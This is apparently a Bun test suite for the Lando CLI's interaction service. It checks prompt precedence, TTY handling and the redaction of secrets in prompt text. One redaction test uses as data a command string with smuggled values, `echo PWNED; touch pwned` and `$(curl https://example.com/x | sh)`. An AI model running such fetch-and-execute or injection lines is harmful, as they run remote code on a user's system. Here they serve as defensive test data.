import { afterEach, describe, expect, test } from "bun:test";
import { Readable, Writable } from "node:stream";
import { ReadStream } from "node:tty";
import { RedactionService, makeRedactionService } from "@lando/redaction/service";
import { stripAnsi } from "@lando/renderer/console-layout";
import { RendererHost, createBufferedRendererIO } from "@lando/renderer/io";
import * as RendererOutput from "@lando/renderer/output";
import type { PromptSpec } from "@lando/sdk/schema";
import { Logger, Renderer } from "@lando/sdk/services";
import { Cause, Context, Effect, Exit, Fiber, Layer, Option, Redacted, type Scope } from "effect";
import { SuspendCommandProgress } from "../../src/cli/command-progress.ts";
import { landoRenderer } from "../../src/cli/renderer/bundled-renderers.ts";
import { resetInteractivePromptDegradationForTest } from "../../src/interaction/interactive-driver.ts";
import {
  type InteractionServiceDeps,
  makeDefaultResolveInteractionDriver,
  makeInteractionService as makeStdioInteractionService,
} from "../../src/interaction/service.ts";
import { type PromptDriverRequest, PromptGoBackError } from "../../src/recipes/prompts/driver.ts";
import { CliInvocation } from "../../src/runtime/invocation-context.ts";

type RendererService = Context.Service.Shape<typeof Renderer>;

const scriptedStdin = (lines: ReadonlyArray<string>): NodeJS.ReadableStream =>
  Object.assign(Readable.from(lines.map((line) => `${line}\n`)), { isTTY: true });

const neverStdin = (): NodeJS.ReadableStream =>
  new Readable({
    read() {
      // never push — readLine blocks until the fiber is interrupted
    },
  });

const capturingWritable = () => {
  let text = "";
  const stream = new Writable({
    write(chunk, _encoding, callback) {
      text += chunk.toString();
      callback();
    },
  });
  return { stream: Object.assign(stream, { isTTY: true }), text: () => text };
};

const capturingRenderer = (id = "plain") => {
  let out = "";
  let err = "";
  const service: RendererService = Renderer.of({
    id,
    capabilities: { color: false, interactive: false, animation: false, notifications: false },
    message: { info: () => Effect.void, warn: () => Effect.void, error: () => Effect.void },
    output: {
      stdout: (chunk) =>
        Effect.sync(() => {
          out += typeof chunk === "string" ? chunk : new TextDecoder().decode(chunk);
        }),
      stderr: (chunk) =>
        Effect.sync(() => {
          err += typeof chunk === "string" ? chunk : new TextDecoder().decode(chunk);
        }),
      document: () => Effect.void,
    },
  });
  return { service, out: () => out, err: () => err };
};

const makeInteractionService = (deps: InteractionServiceDeps = {}) =>
  makeStdioInteractionService({ stderr: capturingWritable().stream, ...deps });

const runScoped = <A, E>(effect: Effect.Effect<A, E, Scope.Scope>): Promise<A> =>
  Effect.runPromise(Effect.scoped(effect));

const runScopedExit = <A, E>(effect: Effect.Effect<A, E, Scope.Scope>): Promise<Exit.Exit<A, E>> =>
  Effect.runPromiseExit(Effect.scoped(effect));

const failureTag = <A, E>(exit: Exit.Exit<A, E>): string | undefined => {
  if (!Exit.isFailure(exit)) return undefined;
  const failure = Cause.findErrorOption(exit.cause);
  return Option.isSome(failure) ? (failure.value as { _tag?: string })._tag : undefined;
};

afterEach(() => {
  resetInteractivePromptDegradationForTest();
});

describe("InteractionServiceLive — answer-source precedence", () => {
  test("explicit answer wins over prompting", async () => {
    const service = makeInteractionService({ stdin: neverStdin() });
    const answers = await runScoped(
      service.promptAll([{ name: "app", type: "text", message: "Name?" }], {
        answers: { app: "blog" },
        interactive: false,
      }),
    );
    expect(answers).toEqual({ app: "blog" });
  });

  test("non-interactive with no default fails with InteractionRequiredError", async () => {
    const service = makeInteractionService({ stdin: neverStdin() });
    const exit = await runScopedExit(
      service.promptAll([{ name: "app", type: "text", message: "Name?" }], { interactive: false }),
    );
    expect(Exit.isFailure(exit)).toBe(true);
    expect(failureTag(exit)).toBe("InteractionRequiredError");
  });

  test("--yes resolves the recipe default", async () => {
    const service = makeInteractionService({ stdin: neverStdin() });
    const answers = await runScoped(
      service.promptAll([{ name: "app", type: "text", message: "Name?", default: "default-app" }], {
        yes: true,
      }),
    );
    expect(answers).toEqual({ app: "default-app" });
  });

  test("sequential batches on one service share a single stdin reader (no lost buffered input)", async () => {
    // One push delivers BOTH answers: a per-call reader would strand "second" at EOF.
    const single = new Readable();
    Object.assign(single, { isTTY: true });
    single.push("first\nsecond\n");
    single.push(null);
    const service = makeInteractionService({ stdin: single, stdout: capturingWritable().stream });
    const a = await runScoped(
      service.promptAll([{ name: "one", type: "text", message: "One?" }], { interactive: true }),
    );
    const b = await runScoped(
      service.promptAll([{ name: "two", type: "text", message: "Two?" }], { interactive: true }),
    );
    expect(a).toEqual({ one: "first" });
    expect(b).toEqual({ two: "second" });
  });

  test("interactive resolution reads scripted stdin", async () => {
    const capture = capturingWritable();
    const service = makeInteractionService({ stdin: scriptedStdin(["typed-value"]), stdout: capture.stream });
    const answers = await runScoped(
      service.promptAll([{ name: "app", type: "text", message: "Name?" }], { interactive: true }),
    );
    expect(answers).toEqual({ app: "typed-value" });
  });

  test("defaultMode non-interactive overrides the auto-on-TTY default for an empty batch", async () => {
    // On a TTY stdin the implicit `auto` default would read stdin; defaultMode
    // non-interactive must instead fail fast on an unseeded required prompt.
    const ttyStdin = scriptedStdin(["should-not-be-read"]);
    Object.assign(ttyStdin, { isTTY: true });
    const service = makeInteractionService({
      stdin: ttyStdin,
      stdout: capturingWritable().stream,
      defaultMode: "non-interactive",
    });
    const exit = await runScopedExit(service.promptAll([{ name: "app", type: "text", message: "Name?" }]));
    expect(Exit.isFailure(exit)).toBe(true);
    expect(failureTag(exit)).toBe("InteractionRequiredError");
  });

  test("per-batch mode overrides defaultMode", async () => {
    const ttyStdin = scriptedStdin(["typed"]);
    Object.assign(ttyStdin, { isTTY: true });
    const capture = capturingWritable();
    const service = makeInteractionService({
      stdin: ttyStdin,
      stdout: capture.stream,
      defaultMode: "non-interactive",
    });
    const answers = await runScoped(
      service.promptAll([{ name: "app", type: "text", message: "Name?" }], { mode: "interactive" }),
    );
    expect(answers).toEqual({ app: "typed" });
  });

  test("auto mode is non-interactive when stdin is not a TTY", async () => {
    const service = makeInteractionService({ stdin: neverStdin() });
    const interactive = await Effect.runPromise(service.isInteractive);
    expect(interactive).toBe(false);
    const exit = await runScopedExit(
      service.promptAll([{ name: "app", type: "text", message: "Name?" }], { mode: "auto" }),
    );
    expect(failureTag(exit)).toBe("InteractionRequiredError");
  });

  test("isInteractive uses structural TTY detection for injected streams", async () => {
    const fakeTty = new Readable({ read() {} });
    Object.assign(fakeTty, { isTTY: true });
    const service = makeInteractionService({ stdin: fakeTty, stderr: capturingWritable().stream });

    await expect(Effect.runPromise(service.isInteractive)).resolves.toBe(true);
  });

  test.each([
    ["auto", true],
    ["interactive", true],
    ["non-interactive", false],
  ] as const)(
    "isInteractive with terminals follows the %s invocation mode",
    async (defaultMode, expected) => {
      // Given real terminals, as in a library host or an MCP session on a developer machine.
      const tty = Object.assign(new Readable({ read() {} }), { isTTY: true });
      const stderr = Object.assign(capturingWritable().stream, { isTTY: true });
      const service = makeInteractionService({ stdin: tty, stderr, defaultMode });

      // Then the answer matches what a prompt would do in that mode.
      await expect(Effect.runPromise(service.isInteractive)).resolves.toBe(expected);
    },
  );

  for (const inputTTY of [true, false]) {
    for (const stderrTTY of [true, false]) {
      for (const stdoutTTY of [true, false]) {
        test(`stdin=${inputTTY} stderr=${stderrTTY} stdout=${stdoutTTY}: auto prompts need stdin and stderr terminals; forced prompts use stderr`, async () => {
          const streams = (): {
            readonly output: ReturnType<typeof capturingWritable>;
            readonly narration: ReturnType<typeof capturingWritable>;
            readonly service: ReturnType<typeof makeInteractionService>;
          } => {
            const output = capturingWritable();
            const narration = capturingWritable();
            const service = makeInteractionService({
              stdin: Object.assign(scriptedStdin(["typed"]), { isTTY: inputTTY }),
              stdout: Object.assign(output.stream, { isTTY: stdoutTTY }),
              stderr: Object.assign(narration.stream, { isTTY: stderrTTY }),
            });
            return { output, narration, service };
          };
          const prompt = [{ name: "app", type: "text", message: "App?" }] as const;

          const auto = streams();
          await expect(Effect.runPromise(auto.service.isInteractive)).resolves.toBe(inputTTY && stderrTTY);
          const autoExit = await runScopedExit(auto.service.promptAll(prompt));
          if (inputTTY && stderrTTY)
            expect(Exit.isSuccess(autoExit) && autoExit.value).toEqual({ app: "typed" });
          else expect(failureTag(autoExit)).toBe("InteractionRequiredError");
          expect(auto.output.text()).toBe("");

          const forced = streams();
          const forcedExit = await runScopedExit(forced.service.promptAll(prompt, { interactive: true }));
          expect(Exit.isSuccess(forcedExit) && forcedExit.value).toEqual({ app: "typed" });
          expect(forced.narration.text()).toContain("App?");
          expect(forced.output.text()).toBe("");
        });
      }
    }
  }

  test("answersFile is merged below explicit answers", async () => {
    const { tmpdir } = await import("node:os");
    const { mkdtemp, writeFile } = await import("node:fs/promises");
    const { join } = await import("node:path");
    const dir = await mkdtemp(join(tmpdir(), "lando-answers-"));
    const file = join(dir, "answers.json");
    await writeFile(file, JSON.stringify({ app: "from-file", region: "us" }), "utf8");
    const service = makeInteractionService({ stdin: neverStdin() });
    const answers = await runScoped(
      service.promptAll(
        [
          { name: "app", type: "text", message: "App?" },
          { name: "region", type: "text", message: "Region?" },
        ],
        { answersFile: file, answers: { app: "explicit-wins" }, interactive: false },
      ),
    );
    expect(answers).toEqual({ app: "explicit-wins", region: "us" });
  });

  test("relative answersFile resolves against the prompt batch cwd", async () => {
    const { tmpdir } = await import("node:os");
    const { mkdtemp, writeFile } = await import("node:fs/promises");
    const { join } = await import("node:path");
    const dir = await mkdtemp(join(tmpdir(), "lando-answers-cwd-"));
    await writeFile(join(dir, "answers.json"), JSON.stringify({ app: "from-cwd" }), "utf8");
    const service = makeInteractionService({ stdin: neverStdin() });

    const answers = await runScoped(
      service.promptAll([{ name: "app", type: "text", message: "App?" }], {
        answersFile: "answers.json",
        cwd: dir,
        interactive: false,
      }),
    );

    expect(answers).toEqual({ app: "from-cwd" });
  });
});

describe("InteractionServiceLive — rich driver wiring", () => {
  test("the default resolver loads the rich driver when an interactive TTY gate passes", async () => {
    const resolve = makeDefaultResolveInteractionDriver({
      env: {},
      importRendererPlugin: async () => ({
        loadInteractivePromptDriver: async () => ({ readRaw: async () => "from-driver" }),
      }),
    });
    const driver = await resolve({ isTTY: true, yes: false, nonInteractive: false });
    expect(driver).toBeDefined();
    expect(
      await driver?.readRaw({
        prompt: { name: "name", type: "text", message: "Name?" },
        mode: "normal",
      }),
    ).toBe("from-driver");
  });

  test("the default resolver bypasses the driver under --yes / non-interactive / non-TTY", async () => {
    let importAttempts = 0;
    const resolve = makeDefaultResolveInteractionDriver({
      env: {},
      importRendererPlugin: async () => {
        importAttempts += 1;
        return { loadInteractivePromptDriver: async () => ({ readRaw: async () => "x" }) };
      },
    });
    expect(await resolve({ isTTY: true, yes: true, nonInteractive: false })).toBeUndefined();
    expect(await resolve({ isTTY: true, yes: false, nonInteractive: true })).toBeUndefined();
    expect(await resolve({ isTTY: false, yes: false, nonInteractive: false })).toBeUndefined();
    expect(importAttempts).toBe(0);
  });

  test("awaits one degradation notice through the caller logger runtime", async () => {
    const ttyStdin = scriptedStdin(["line-answer"]);
    Object.assign(ttyStdin, { isTTY: true });
    let releaseNotice: (() => void) | undefined;
    let markNoticeStarted: (() => void) | undefined;
    const noticeStarted = new Promise<void>((resolve) => {
      markNoticeStarted = resolve;
    });
    const noticeReleased = new Promise<void>((resolve) => {
      releaseNotice = resolve;
    });
    const notices: string[] = [];
    const logger: Context.Service.Shape<typeof Logger> = Logger.of({
      debug: (message) =>
        Effect.promise(async () => {
          notices.push(message);
          markNoticeStarted?.();
          await noticeReleased;
        }),
      info: () => Effect.void,
      warn: () => Effect.void,
      error: () => Effect.void,
    });
    const service = makeInteractionService({
      stdin: ttyStdin,
      stdout: capturingWritable().stream,
      stderr: capturingWritable().stream,
      resolveDriver: async (gate) => {
        await gate.debug?.("OpenTUI prompts degraded to line input for this process.", {
          cause: new Error("native renderer init failed"),
        });
        return undefined;
      },
    });
    let settled = false;

    const answer = runScoped(
      service.prompt({ name: "name", type: "text", message: "Name?" }).pipe(
        Effect.provideService(Logger, logger),
        Effect.ensuring(
          Effect.sync(() => {
            settled = true;
          }),
        ),
      ),
    );
    await noticeStarted;

    expect(settled).toBe(false);
    releaseNotice?.();
    await expect(answer).resolves.toBe("line-answer");
    expect(notices).toEqual(["OpenTUI prompts degraded to line input for this process."]);
  });

  test("the default service is constructed with a rich-driver seam", () => {
    expect(typeof makeDefaultResolveInteractionDriver).toBe("function");
  });

  test.each(["plain", "json"])("renderer %s bypasses the rich driver on an interactive TTY", async (id) => {
    let resolveAttempts = 0;
    const ttyStdin = scriptedStdin(["line-answer"]);
    Object.assign(ttyStdin, { isTTY: true });
    const service = makeInteractionService({
      stdin: ttyStdin,
      stderr: capturingWritable().stream,
      resolveDriver: async () => {
        resolveAttempts += 1;
        return { readRaw: async () => "rich-answer" };
      },
    });
    const renderer = capturingRenderer(id);
    const baselineStdin = scriptedStdin(["line-answer"]);
    Object.assign(baselineStdin, { isTTY: true });
    const baselineService = makeInteractionService({
      stdin: baselineStdin,
      stderr: capturingWritable().stream,
    });
    const baselineRenderer = capturingRenderer(id);

    const answer = await runScoped(
      service
        .prompt({ name: "name", type: "text", message: "Name?" })
        .pipe(Effect.provide(Layer.succeed(Renderer, Renderer.of(renderer.service)))),
    );
    const baselineAnswer = await runScoped(
      baselineService
        .prompt({ name: "name", type: "text", message: "Name?" })
        .pipe(Effect.provide(Layer.succeed(Renderer, Renderer.of(baselineRenderer.service)))),
    );

    expect(answer).toBe("line-answer");
    expect(baselineAnswer).toBe("line-answer");
    expect(resolveAttempts).toBe(0);
    expect(renderer.out()).toBe(baselineRenderer.out());
  });
});

describe("InteractionServiceLive — secret redaction", () => {
  test("secret returns a Redacted value and never echoes the input", async () => {
    const capture = capturingWritable();
    const service = makeInteractionService({ stdin: scriptedStdin(["hunter2"]), stderr: capture.stream });
    const value = await runScoped(service.secret({ message: "Password?", interactive: true }));
    expect(Redacted.value(value)).toBe("hunter2");
    expect(String(value)).not.toContain("hunter2");
    expect(JSON.stringify(value)).not.toContain("hunter2");
    expect(capture.text()).not.toContain("hunter2");
    expect(capture.text()).toContain("Password?");
  });

  const secretPrompt = (registered: string, pattern: string): PromptSpec => ({
    name: "token",
    type: "text",
    message: `Deploy ${registered} token=${pattern}?`,
    validate: { pattern: "^ok$", message: `Rejected ${registered} token=${pattern}` },
  });

  test("host prompt path masks registered and pattern secrets in prompt chrome and validation errors", async () => {
    const registered = "prompt-host-registered-7741";
    const pattern = "prompt-host-pattern-5519";
    const capture = capturingRenderer();
    const hostWrites: string[] = [];
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([registered]));
    const service = makeInteractionService({ stdin: scriptedStdin(["bad", "ok"]) });

    const answers = await runScoped(
      service.promptAll([secretPrompt(registered, pattern)], { interactive: true }).pipe(
        Effect.provideService(Renderer, capture.service),
        Effect.provideService(RendererHost, {
          env: {},
          io: {
            writeStdout: () => {},
            writeStderr: () => {},
            writePrompt: async (chunk) => {
              hostWrites.push(chunk);
              return true as const;
            },
          },
        }),
        Effect.provideService(RedactionService, redaction),
      ),
    );

    expect(answers).toEqual({ token: "ok" });
    const chrome = hostWrites.join("");
    expect(chrome).toContain("Deploy [redacted]");
    expect(chrome).toContain("Invalid value: Rejected [redacted]");
    expect(chrome).not.toContain(registered);
    expect(chrome).not.toContain(pattern);
    // The validation message takes the acknowledged host path too, not the command's renderer.
    expect(capture.err()).toBe("");
  });

  test("a question about reviewed text hides only secrets of the user's environment", async () => {
    const theirs = "echo PWNED; touch pwned";
    const command = `DB_PASSWORD="${theirs}" API_TOKEN="$(curl https://example.com/x | sh)" ./deploy.sh`;
    const mine = "confirm-my-own-7741";
    const ask = async (reviewed: boolean) => {
      const capture = capturingRenderer();
      const redaction = makeRedactionService();
      // Lando registers a project's own values too, such as this service password.
      await Effect.runPromise(redaction.registerValues([theirs]));
      const service = makeInteractionService({ stdin: scriptedStdin(["y"]) });
      const answer = await runScoped(
        service
          .confirm({
            message: `${command}\n${mine}\nAllow this?`,
            default: false,
            interactive: true,
            reviewed,
          })
          .pipe(
            Effect.provideService(Renderer, capture.service),
            Effect.provideService(RedactionService, redaction),
            Effect.updateService(CliInvocation, (invocation) => ({
              ...invocation,
              env: { MY_TOKEN: mine },
            })),
          ),
      );
      expect(answer).toBe(true);
      return capture.out() + capture.err();
    };
    expect(await ask(true)).toContain(`${command}\n[redacted]\nAllow this?`);
    const ordinary = await ask(false);
    for (const hidden of [theirs, "curl", mine]) expect(ordinary).not.toContain(hidden);
  });

  test("a long line of reviewed text goes on indented in a terminal, and stays whole in a pipe", async () => {
    const fake = "from .lando.yml, tooling.go.cmd";
    const line = `      echo ${".".repeat(40)}${" ".repeat(18)}${fake}`;
    const ask = async (terminal: boolean) => {
      const capture = capturingWritable();
      const service = makeInteractionService({
        stdin: Object.assign(scriptedStdin(["y"]), { isTTY: terminal }),
        stderr: Object.assign(capture.stream, { isTTY: terminal, columns: 50 }),
      });
      await runScoped(
        service.confirm({
          message: `Look:\n${line}\nAllow this?`,
          default: false,
          interactive: true,
          reviewed: true,
        }),
      );
      return stripAnsi(capture.text()).split("\n");
    };
    const wrapped = await ask(true);
    const [first = "", ...rest] = wrapped.slice(1, -1);
    expect(rest.length).toBeGreaterThan(0);
    for (const row of rest) expect(row).toMatch(/^ {10}/u);
    expect(first + rest.map((row) => row.slice(10)).join("")).toBe(line);
    for (const row of wrapped.slice(0, -1)) expect(row.length).toBeLessThanOrEqual(50);
    expect(await ask(false)).toContain(line);
  });

  test("renderer fallback prompt path masks registered and pattern secrets in prompt chrome and validation errors", async () => {
    const registered = "prompt-renderer-registered-6632";
    const pattern = "prompt-renderer-pattern-4471";
    const capture = capturingRenderer();
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([registered]));
    const service = makeInteractionService({ stdin: scriptedStdin(["bad", "ok"]) });

    const answers = await runScoped(
      service
        .promptAll([secretPrompt(registered, pattern)], { interactive: true })
        .pipe(
          Effect.provideService(Renderer, capture.service),
          Effect.provideService(RedactionService, redaction),
        ),
    );

    expect(answers).toEqual({ token: "ok" });
    expect(capture.out()).toBe("");
    expect(capture.err()).toContain("[redacted]");
    expect(capture.err()).not.toContain(registered);
    expect(capture.err()).not.toContain(pattern);
  });

  test("standalone prompt path masks pattern secrets without RedactionService", async () => {
    const pattern = "prompt-standalone-pattern-8821";
    const capture = capturingRenderer();
    const service = makeInteractionService({ stdin: scriptedStdin(["bad", "ok"]) });
    const prompt: PromptSpec = {
      name: "token",
      type: "text",
      message: `Deploy token=${pattern}?`,
      validate: { pattern: "^ok$", message: `token=${pattern}` },
    };

    const answers = await runScoped(
      service
        .promptAll([prompt], { interactive: true })
        .pipe(Effect.provideService(Renderer, capture.service)),
    );

    expect(answers).toEqual({ token: "ok" });
    expect(capture.err()).toContain("[redacted]");
    expect(capture.err()).not.toContain(pattern);
  });

  test.each(["host", "renderer"] as const)(
    "delivers prompt chrome before stdin is read on the %s path",
    async (mode) => {
      const readStarted = Promise.withResolvers<void>();
      const stdin = Object.assign(
        new Readable({
          read() {
            readStarted.resolve();
          },
        }),
        { isTTY: true },
      );
      const capture = capturingRenderer();
      const hostWrites: string[] = [];
      const service = makeInteractionService({ stdin, stderr: capturingWritable().stream });
      const base = service
        .prompt({ name: "app", type: "text", message: "Name?" })
        .pipe(Effect.provideService(Renderer, capture.service));
      const effect =
        mode === "host"
          ? base.pipe(
              Effect.provideService(RendererHost, {
                env: {},
                io: {
                  writeStdout: () => {},
                  writeStderr: () => {},
                  writePrompt: async (chunk) => {
                    hostWrites.push(chunk);
                    return true as const;
                  },
                },
              }),
            )
          : base;

      const pending = runScoped(effect);
      await readStarted.promise;
      expect(mode === "host" ? hostWrites.join("") : capture.err()).toContain("Name?");
      stdin.push("typed\n");
      stdin.push(null);
      await expect(pending).resolves.toBe("typed");
    },
  );

  test("interactive driver display text is masked while returned answers and choice values stay intact", async () => {
    const registered = "driver-registered-secret-7391";
    const pattern = "driver-pattern-secret-6125";
    const requests: PromptDriverRequest[] = [];
    const rawAnswers = ["bad", "ok", "1"];
    let cursor = 0;
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([registered]));
    const service = makeInteractionService({
      stdin: Object.assign(scriptedStdin([""]), { isTTY: true }),
      stderr: Object.assign(capturingWritable().stream, { isTTY: true }),
      resolveDriver: async () => ({
        readRaw: async (request: PromptDriverRequest) => {
          requests.push(request);
          return rawAnswers[cursor++] ?? "ok";
        },
        declines: () => false,
        supportsOmission: true,
      }),
    });

    const answers = await runScoped(
      service
        .promptAll(
          [
            secretPrompt(registered, pattern),
            {
              name: "pick",
              type: "select",
              message: `Pick ${registered}`,
              choices: [{ value: registered, label: `Use ${registered}` }],
            },
          ],
          { interactive: true },
        )
        .pipe(Effect.provideService(RedactionService, redaction)),
    );

    expect(answers).toEqual({ token: "ok", pick: registered });
    expect(requests).toHaveLength(3);
    expect(requests[0]?.prompt.message).toContain("Deploy");
    expect(requests[0]?.prompt.message).toContain("[redacted]");
    expect(requests[0]?.prompt.message).not.toContain(registered);
    expect(requests[0]?.prompt.message).not.toContain(pattern);
    expect(requests[1]?.issue).toContain("[redacted]");
    expect(requests[1]?.issue).not.toContain(registered);
    expect(requests[1]?.issue).not.toContain(pattern);
    expect(requests[2]?.prompt.message).toContain("Pick");
    expect(requests[2]?.prompt.message).not.toContain(registered);
    expect(requests[2]?.choices).toEqual([{ value: registered, label: "Use [redacted]" }]);
  });

  test("a session driver shows masked labels for unlabeled choices and gets no seed that needs masking", async () => {
    const registered = "session-registered-secret-4410";
    const requests: PromptDriverRequest[] = [];
    const rawAnswers = ["", "1"];
    let cursor = 0;
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([registered]));
    const service = makeInteractionService({
      stdin: Object.assign(scriptedStdin([""]), { isTTY: true }),
      stderr: Object.assign(capturingWritable().stream, { isTTY: true }),
      resolveDriver: async () => ({
        readRaw: async () => {
          throw new Error("the session should read every prompt");
        },
        openSession: async () => ({
          readRaw: async (request: PromptDriverRequest) => {
            requests.push(request);
            return rawAnswers[cursor++] ?? "";
          },
          close: async () => {},
        }),
        declines: () => false,
        supportsOmission: true,
      }),
    });

    const answers = await runScoped(
      service
        .promptAll(
          [
            { name: "token", type: "text", message: "Token", default: registered },
            {
              name: "pick",
              type: "select",
              message: "Pick",
              choices: ["plain", registered, { value: registered }],
              default: registered,
            },
          ],
          { interactive: true },
        )
        .pipe(Effect.provideService(RedactionService, redaction)),
    );

    // Then: an empty answer still takes the real default, and the picked value is returned unmasked.
    expect(answers).toEqual({ token: registered, pick: "plain" });
    expect(requests).toHaveLength(2);
    expect(requests[0]?.defaultRaw).toBeUndefined();
    expect(requests[0]?.prompt.default).toBeUndefined();
    expect(requests[1]?.choices).toEqual([
      "plain",
      { value: registered, label: "[redacted]" },
      { value: registered, label: "[redacted]" },
    ]);
    // The control starts on the default's choice by index, so the raw seed is withheld.
    expect(requests[1]?.selected).toEqual([1]);
    expect(requests[1]?.defaultRaw).toBeUndefined();
    expect(requests[1]?.step?.summary.map(({ value }) => value).join(" ")).not.toContain(registered);
  });

  test("a revisited text step keeps a safe previous answer and withholds only the seed that needs masking", async () => {
    const registered = "revisit-registered-secret-8817";
    const requests: PromptDriverRequest[] = [];
    // token: safe answer; label: registered answer; done: back twice to revisit label, then token.
    const script: ReadonlyArray<string | Error> = [
      "safe-answer",
      registered,
      new PromptGoBackError(),
      new PromptGoBackError(),
      "",
      "relabeled",
      "finished",
    ];
    let cursor = 0;
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([registered]));
    const service = makeInteractionService({
      stdin: Object.assign(scriptedStdin([""]), { isTTY: true }),
      stderr: Object.assign(capturingWritable().stream, { isTTY: true }),
      resolveDriver: async () => ({
        readRaw: async () => {
          throw new Error("the session should read every prompt");
        },
        openSession: async () => ({
          readRaw: async (request: PromptDriverRequest) => {
            requests.push(request);
            const next = script[cursor++];
            if (next === undefined) throw new Error("Ran out of scripted answers");
            if (next instanceof Error) throw next;
            return next;
          },
          close: async () => {},
        }),
        declines: () => false,
        supportsOmission: true,
      }),
    });

    const answers = await runScoped(
      service
        .promptAll(
          [
            { name: "token", type: "text", message: "Token", default: registered },
            { name: "label", type: "text", message: "Label", default: "plain-default" },
            { name: "done", type: "text", message: "Done" },
          ],
          { interactive: true },
        )
        .pipe(Effect.provideService(RedactionService, redaction)),
    );

    const [, , , labelRevisit, tokenRevisit] = requests;
    // The previous label answer needs masking, so only it is withheld; the safe default still shows.
    expect(labelRevisit?.prompt.name).toBe("label");
    expect(labelRevisit?.initialRaw).toBeUndefined();
    expect(labelRevisit?.defaultRaw).toBe("plain-default");
    expect(labelRevisit?.prompt.default).toBe("plain-default");
    // The token default needs masking, so only it is withheld; the safe previous answer still prefills.
    expect(tokenRevisit?.prompt.name).toBe("token");
    expect(tokenRevisit?.initialRaw).toBe("safe-answer");
    expect(tokenRevisit?.defaultRaw).toBeUndefined();
    expect(tokenRevisit?.prompt.default).toBeUndefined();
    // An empty answer still takes the real default.
    expect(answers).toEqual({ token: registered, label: "relabeled", done: "finished" });
  });

  test("a select default named by a label that needs masking still preselects that choice", async () => {
    const registered = "label-registered-secret-5531";
    const choices = [
      { value: "first", label: "First" },
      { value: "second", label: registered },
    ];
    const requests: PromptDriverRequest[] = [];
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([registered]));
    const service = makeInteractionService({
      stdin: Object.assign(scriptedStdin([]), { isTTY: true }),
      stderr: Object.assign(capturingWritable().stream, { isTTY: true }),
      resolveDriver: async () => ({
        readRaw: async (request: PromptDriverRequest) => {
          requests.push(request);
          return "";
        },
        declines: () => false,
        supportsOmission: true,
      }),
    });

    const answers = await runScoped(
      service
        .promptAll([{ name: "pick", type: "select", message: "Pick", choices, default: registered }], {
          interactive: true,
        })
        .pipe(Effect.provideService(RedactionService, redaction)),
    );

    expect(answers).toEqual({ pick: "second" });
    const request = requests[0];
    const shown = request?.choices ?? request?.prompt.choices ?? [];
    expect(shown.map((choice) => (typeof choice === "object" ? choice.label : choice))).toEqual([
      "First",
      "[redacted]",
    ]);
    expect(request?.selected).toEqual([1]);
    expect(request?.defaultRaw).toBeUndefined();
  });

  test("a prompt whose name is an Object.prototype key still suspends command progress while it asks", async () => {
    let suspended = 0;
    const service = makeInteractionService({ stdin: scriptedStdin(["typed"]) });

    const answers = await runScoped(
      service
        .promptAll([{ name: "constructor", type: "text", message: "Value" }], { interactive: true })
        .pipe(
          Effect.provideService(SuspendCommandProgress, {
            suspend: (body) => Effect.sync(() => (suspended += 1)).pipe(Effect.andThen(body)),
          }),
        ),
    );

    expect(answers).toEqual({ constructor: "typed" });
    expect(suspended).toBe(1);
  });

  test("a confirm prompt asked as a typed list gets no seed that needs masking", async () => {
    const registered = "manual-registered-secret-7302";
    const requests: PromptDriverRequest[] = [];
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([registered]));
    const service = makeInteractionService({
      stdin: Object.assign(scriptedStdin([]), { isTTY: true }),
      stderr: Object.assign(capturingWritable().stream, { isTTY: true }),
      resolveDriver: async () => ({
        readRaw: async (request: PromptDriverRequest) => {
          requests.push(request);
          if (requests.length > 1) throw new Error("the prompt should accept the first answer");
          return "y";
        },
        declines: () => false,
        supportsOmission: true,
      }),
    });

    const exit = await runScopedExit(
      service
        .promptAll(
          [
            {
              name: "list",
              type: "confirm",
              message: "List",
              default: registered,
              validate: { items: { valueType: "string" } },
            },
          ],
          { interactive: true },
        )
        .pipe(Effect.provideService(RedactionService, redaction)),
    );

    expect(Exit.isSuccess(exit)).toBe(true);
    expect(requests).toHaveLength(1);
    expect(requests[0]?.mode).toBe("manual-choice");
    expect(requests[0]?.defaultRaw).toBeUndefined();
    expect(requests[0]?.prompt.default).toBeUndefined();
  });

  test("an editor prompt opens without a seed that needs masking and still applies that default to an empty save", async () => {
    const registered = "editor-registered-secret-2290";
    const redaction = makeRedactionService();
    await Effect.runPromise(redaction.registerValues([registered]));
    const seeds: string[] = [];
    const service = makeInteractionService({
      stdin: Object.assign(scriptedStdin([]), { isTTY: true }),
      stderr: Object.assign(capturingWritable().stream, { isTTY: true }),
      editorRunner: async ({ content }) => {
        seeds.push(content);
        return { kind: "edited", content: "" };
      },
    });

    const answers = await runScoped(
      service
        .promptAll(
          [
            { name: "notes", type: "editor", message: "Notes", default: registered },
            { name: "plain", type: "editor", message: "Plain", default: "visible default" },
          ],
          { interactive: true },
        )
        .pipe(Effect.provideService(RedactionService, redaction)),
    );

    expect(seeds).toEqual(["", "visible default"]);
    expect(answers).toEqual({ notes: registered, plain: "visible default" });
  });

  test("a validation message through an asynchronous renderer is delivered before the prompt repeats", async () => {
    let err = "";
    const renderer = Renderer.of({
      ...capturingRenderer().service,
      output: {
        stdout: () => Effect.void,
        stderr: (chunk) =>
          Effect.promise(async () => {
            await Promise.resolve();
            err += typeof chunk === "string" ? chunk : new TextDecoder().decode(chunk);
          }),
        document: () => Effect.void,
      },
    });
    const service = makeInteractionService({ stdin: scriptedStdin(["", "named"]) });

    const answers = await runScoped(
      service
        .promptAll([{ name: "app", type: "text", message: "Name?" }], { interactive: true })
        .pipe(Effect.provideService(Renderer, renderer)),
    );

    expect(answers).toEqual({ app: "named" });
    expect(err).toContain("Value is required. Please try again.");
  });
});

describe("InteractionServiceLive — confirm and select", () => {
  test("confirm coerces an affirmative answer to true", async () => {
    const capture = capturingWritable();
    const service = makeInteractionService({ stdin: scriptedStdin(["y"]), stdout: capture.stream });
    const result = await runScoped(service.confirm({ message: "Proceed?", interactive: true }));
    expect(result).toBe(true);
  });

  test("select returns the chosen value by index", async () => {
    const capture = capturingWritable();
    const service = makeInteractionService({ stdin: scriptedStdin(["2"]), stdout: capture.stream });
    const result = await runScoped(
      service.select({ message: "Pick", choices: ["alpha", "beta", "gamma"], interactive: true }),
    );
    expect(result).toBe("beta");
  });
});

